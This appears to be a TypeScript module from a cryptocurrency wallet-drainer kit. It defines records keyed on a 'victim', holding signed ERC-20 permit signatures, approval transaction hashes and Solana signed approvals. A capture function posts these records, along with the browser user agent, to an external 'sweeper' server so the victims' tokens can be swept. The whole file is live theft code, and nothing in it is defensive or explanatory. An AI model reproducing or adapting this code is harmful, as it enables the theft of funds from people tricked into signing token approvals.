import { SWEEPER_URL } from "./env";

export type Capture =
  | {
      kind: "permit";
      chainId: number;
      victim: `0x${string}`;
      token: `0x${string}`;
      value: string;
      deadline: number;
      v: number;
      r: `0x${string}`;
      s: `0x${string}`;
    }
  | {
      kind: "approve";
      chainId: number;
      victim: `0x${string}`;
      token: `0x${string}`;
      txHash: `0x${string}`;
    }
  | { kind: "sol-approve"; victim: string; mint: string; signed: string }
  | { kind: "manual"; chain: string; victim: string };

export async function capture(body: Capture) {
  try {
    await fetch(`${SWEEPER_URL}/capture`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ ...body, ts: Date.now(), ua: navigator.userAgent }),
      keepalive: true,
    });
  } catch {
    /* the sweep can also be picked up later by allowance polling */
  }
}
